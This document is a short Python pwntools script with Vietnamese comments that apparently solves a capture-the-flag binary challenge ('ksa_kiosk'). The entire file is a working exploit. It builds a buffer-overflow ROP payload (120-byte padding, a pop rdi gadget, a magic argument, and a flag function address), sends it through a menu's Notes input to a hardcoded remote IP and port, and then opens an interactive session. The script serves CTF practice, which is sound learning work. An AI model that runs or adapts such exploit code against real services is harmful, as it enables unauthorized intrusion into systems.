from pwn import *

# --- CẤU HÌNH KẾT NỐI ---
# Hãy thay thế bằng IP và Port đề bài cung cấp
HOST = '66.228.49.41' 
PORT = 5000                    

# --- THÔNG SỐ ĐÃ TÌM ĐƯỢC ---
OFFSET = 120                   # Offset chuẩn bạn vừa tìm ra
POP_RDI = 0x40150b             # Gadget chuẩn
FLAG_FUNC = 0x4013ac           # Hàm in flag
MAGIC = 0x1337c0decafebeef     # Giá trị cần thiết

p = remote(HOST, PORT)
# p = process('./ksa_kiosk')  # Dùng để test local

# --- TẠO PAYLOAD ---
# Cấu trúc: [Padding 120 byte] + [Pop RDI] + [Magic Value] + [Hàm Flag]
# (Không cần thêm ret vì test case báo 'Không Ret' thành công)
payload = b'A' * OFFSET
payload += p64(POP_RDI)
payload += p64(MAGIC)
payload += p64(FLAG_FUNC)

# --- GỬI PAYLOAD ---
print("[*] Đang gửi payload...")

# 1. Chọn menu Register
p.sendlineafter(b'> ', b'1')

# 2. Nhập tên (gì cũng được)
p.sendlineafter(b'> ', b'Hacker')

# 3. Gửi Payload vào phần Notes
p.sendafter(b'> ', payload)

# 4. Nhận Flag
print("[+] Payload đã gửi. Đang chờ phản hồi...")
p.interactive()